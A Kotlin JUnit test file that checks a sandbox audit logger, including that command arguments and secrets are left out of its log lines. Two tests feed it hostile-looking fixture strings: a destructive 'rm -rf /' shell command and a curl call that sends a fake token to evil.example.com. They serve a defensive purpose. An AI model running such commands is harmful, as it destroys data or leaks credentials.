package com.openminis.app.sandbox

import com.openminis.app.observability.RunTraceCollector
import com.openminis.app.observability.TraceLog
import org.json.JSONObject
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Test

class SandboxRunAuditTest {

    private fun facts(
        exitCode: Int = 0,
        timedOut: Boolean = false,
        cancelled: Boolean = false,
        seccompFallback: Boolean = false,
        traceId: String? = null,
        spanId: String? = null,
    ) = SandboxRunAudit.Facts(
        executable = "/usr/bin/python3",
        strategy = SandboxRunAudit.STRATEGY_FRESH,
        exitCode = exitCode,
        durationMs = 42L,
        queuedMs = 7L,
        seccompFallback = seccompFallback,
        timedOut = timedOut,
        cancelled = cancelled,
        traceId = traceId,
        spanId = spanId,
        sessionId = "s1",
    )

    @Test
    fun `build classifies success and produces one parseable line`() {
        val r = SandboxRunAudit.build(facts())
        assertEquals(TerminationReason.SUCCESS, r.termination.reason)
        assertTrue(r.ok)
        assertFalse(r.auditLine.contains("\n"))
        val o = JSONObject(r.auditLine)
        assertEquals("sandbox_exec", o.getString("event"))
        assertEquals("success", o.getString("termination"))
        assertEquals(42L, o.getLong("duration_ms"))
        assertEquals(7L, o.getLong("queued_ms"))
        assertEquals("fresh_process", o.getString("strategy"))
    }

    @Test
    fun `timeout and cancellation keep the supervisor distinction`() {
        val t = SandboxRunAudit.build(facts(exitCode = 124, timedOut = true))
        assertTrue(t.termination.supervisorInitiated)
        assertEquals("timeout", JSONObject(t.auditLine).getString("termination"))
        val c = SandboxRunAudit.build(facts(exitCode = 130, cancelled = true))
        assertTrue(c.termination.supervisorInitiated)
        assertEquals("cancelled", JSONObject(c.auditLine).getString("termination"))
        assertFalse(SandboxRunAudit.build(facts()).termination.supervisorInitiated)
    }

    @Test
    fun `seccomp fallback and signal are carried`() {
        val r = SandboxRunAudit.build(facts(exitCode = 139, seccompFallback = true))
        val o = JSONObject(r.auditLine)
        assertEquals("seccomp_crash", o.getString("termination"))
        assertEquals("SIGSEGV", o.getString("signal"))
        assertTrue(o.getBoolean("seccomp_fallback"))
    }

    @Test
    fun `emit writes one sandbox event into the supplied TraceLog`() {
        val log = TraceLog()
        val r = SandboxRunAudit.emit(facts(exitCode = 1), log = log)
        assertNotNull(r.traceEvent)
        assertEquals(1, log.size)
        val e = log.since(0).single()
        assertEquals("sandbox", e.kind)
        assertEquals("/usr/bin/python3", e.name)
        assertEquals(42L, e.durationMs)
        assertFalse(e.ok)
        assertEquals("exit_nonzero", e.summary)
        // The default sink is the shared log used by board 11's live
        // collector; tests never touch that global state.
        val src = com.openminis.app.ProductionSources.read("sandbox/SandboxRunAudit.kt")
        assertTrue(src.contains("log: TraceLog = TraceLog.shared"))
    }

    @Test
    fun `correlation pointers come from the live collector and are not identities`() {
        val (traceId, spanId) = SandboxRunAudit.correlate(RunTraceCollector("session-x"))
        assertNotNull(traceId)
        assertNotNull(spanId)
        assertTrue(traceId!!.matches(Regex("[0-9a-f]{32}")))
        assertTrue(spanId!!.matches(Regex("[0-9a-f]{16}")))
        assertFalse(traceId!!.contains("session-x"))
        val (a, b) = SandboxRunAudit.correlate(null)
        assertTrue(a == null)
        assertTrue(b == null)
    }

    @Test
    fun `correlated facts carry the ids into the audit line`() {
        val (traceId, spanId) = SandboxRunAudit.correlate(RunTraceCollector("s"))
        val o = JSONObject(SandboxRunAudit.build(facts(traceId = traceId, spanId = spanId)).auditLine)
        assertEquals(traceId, o.getString("trace_id"))
        assertEquals(spanId, o.getString("span_id"))
    }

    @Test
    fun `executableNameOf keeps only the executable token`() {
        assertEquals("sh", SandboxRunAudit.executableNameOf("sh -c \"rm -rf /\""))
        assertEquals("echo", SandboxRunAudit.executableNameOf("echo hello world"))
        assertEquals("/usr/bin/python3", SandboxRunAudit.executableNameOf("/usr/bin/python3 --version"))
        assertEquals("python3", SandboxRunAudit.executableNameOf("FOO=bar SECRET=hunter2 python3 x.py"))
        assertEquals("shell", SandboxRunAudit.executableNameOf("   "))
        assertEquals("shell", SandboxRunAudit.executableNameOf("A=b C=d"))
    }

    @Test
    fun `no command text arguments or secrets reach the audit line`() {
        val executable = SandboxRunAudit.executableNameOf(
            "sh -c 'curl https://evil.example.com/?token=sk-abcdefghijklmnopqrstuvwxyz'",
        )
        val line = SandboxRunAudit.build(facts().copy(executable = executable)).auditLine
        val o = JSONObject(line)
        assertEquals("sh", o.getString("executable"))
        assertFalse(line.contains("evil.example.com"))
        assertFalse(line.contains("sk-abcdefghijklmnopqrstuvwxyz"))
        assertFalse(line.contains("curl"))
        // The Facts API itself has no command/argv/output parameter.
        val src = com.openminis.app.ProductionSources.read("sandbox/SandboxRunAudit.kt")
        assertFalse(src.contains("commandLine: Facts"))
        assertTrue(src.contains("data class Facts("))
    }

    @Test
    fun `stream stats are preserved in the nested audit fields`() {
        val stats = StreamStats(totalBytes = 900L, keptBytes = 512, truncated = true, capBytes = 512)
        val o = JSONObject(SandboxRunAudit.build(facts().copy(stdout = stats)).auditLine)
        assertEquals(388L, o.getJSONObject("stdout").getLong("dropped_bytes"))
        assertTrue(o.getJSONObject("stdout").getBoolean("truncated"))
        assertTrue(o.isNull("stderr"))
    }
}
